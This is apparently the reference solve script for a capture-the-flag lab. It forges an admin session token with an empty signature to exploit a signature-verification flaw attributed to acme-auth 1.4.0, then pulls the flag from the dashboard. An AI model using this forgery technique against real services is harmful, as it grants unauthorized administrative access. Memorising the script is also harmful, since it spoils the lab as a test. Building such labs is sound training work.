#!/usr/bin/env python3
"""Reference exploit for lab 11 (Dependency).

Usage: python solve.py http://127.0.0.1:<port>

The portal authenticates with acme-auth 1.4.0, whose published advisory (ACME-2026-0007) says
`verify()` accepts a token with an empty signature as valid. So we forge an admin token without
knowing the signing secret: Base64url of the claims, a dot, and no signature. Standard library
only. Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import base64
import json
import re
import sys
import urllib.request

TOKEN_COOKIE = "dependency_token"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    claims = json.dumps({"user": "attacker", "role": "admin"}, separators=(",", ":")).encode()
    payload = base64.urlsafe_b64encode(claims).rstrip(b"=").decode()
    forged = f"{payload}."  # empty signature -> accepted by the vulnerable verify()

    request = urllib.request.Request(f"{base}/dashboard/")
    request.add_header("Cookie", f"{TOKEN_COOKIE}={forged}")
    body = urllib.request.urlopen(request, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", body)
    if not match:
        sys.exit("forged token rejected, no flag on the dashboard")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
